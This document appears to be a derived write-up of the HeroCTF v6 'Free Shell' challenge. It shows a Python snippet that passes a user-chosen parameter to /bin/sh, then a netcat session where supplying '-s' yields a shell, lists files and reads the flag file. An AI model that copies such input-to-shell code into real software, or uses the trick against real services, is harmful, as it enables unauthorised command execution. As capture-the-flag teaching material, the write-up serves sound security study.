# Free Shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1695F4256CC504F6`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Misc/Free_Shell/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/Free_Shell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

Your goal is to find a valid solution to acquire a shell on the remote server. Once you have discovered a valid solution locally, you can test it on: nc misc.heroctf.fr 7000 Format : <REDACTED_FLAG> Author : xanhacks

## Concept

Your goal is to find a valid solution to acquire a shell on the remote server. Once you have discovered a valid solution locally, you can test it on: nc misc.heroctf.fr 7000 Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for Free Shell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up
- Write Up (command 2)

## Tools

netcat, python

## Phases

### analysis: Write Up

You need to find the correct /bin/sh parameter that will allows you to get a shell. You can use the -s flag, for Read STDIN.

```python
command = [
    "/bin/sh",
    input("Choose param: "),
    os.urandom(32).hex(),
    os.urandom(32).hex(),
    os.urandom(32).hex()
]
subprocess.run(command)
```

### analysis: Write Up (command 2)

You need to find the correct /bin/sh parameter that will allows you to get a shell. You can use the -s flag, for Read STDIN.

```bash
nc misc.heroctf.fr 7000
Welcome to the free shell service!
Your goal is to obtain a shell.
Choose param: -s
ls
entrypoint.sh
flag_5MZlXDu0VEMNaXTQsiDqzpaPm5r5xm1d.txt
free_shell.py
cat flag_*
<REDACTED_FLAG>
```

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Misc/Free_Shell/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/Free_Shell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
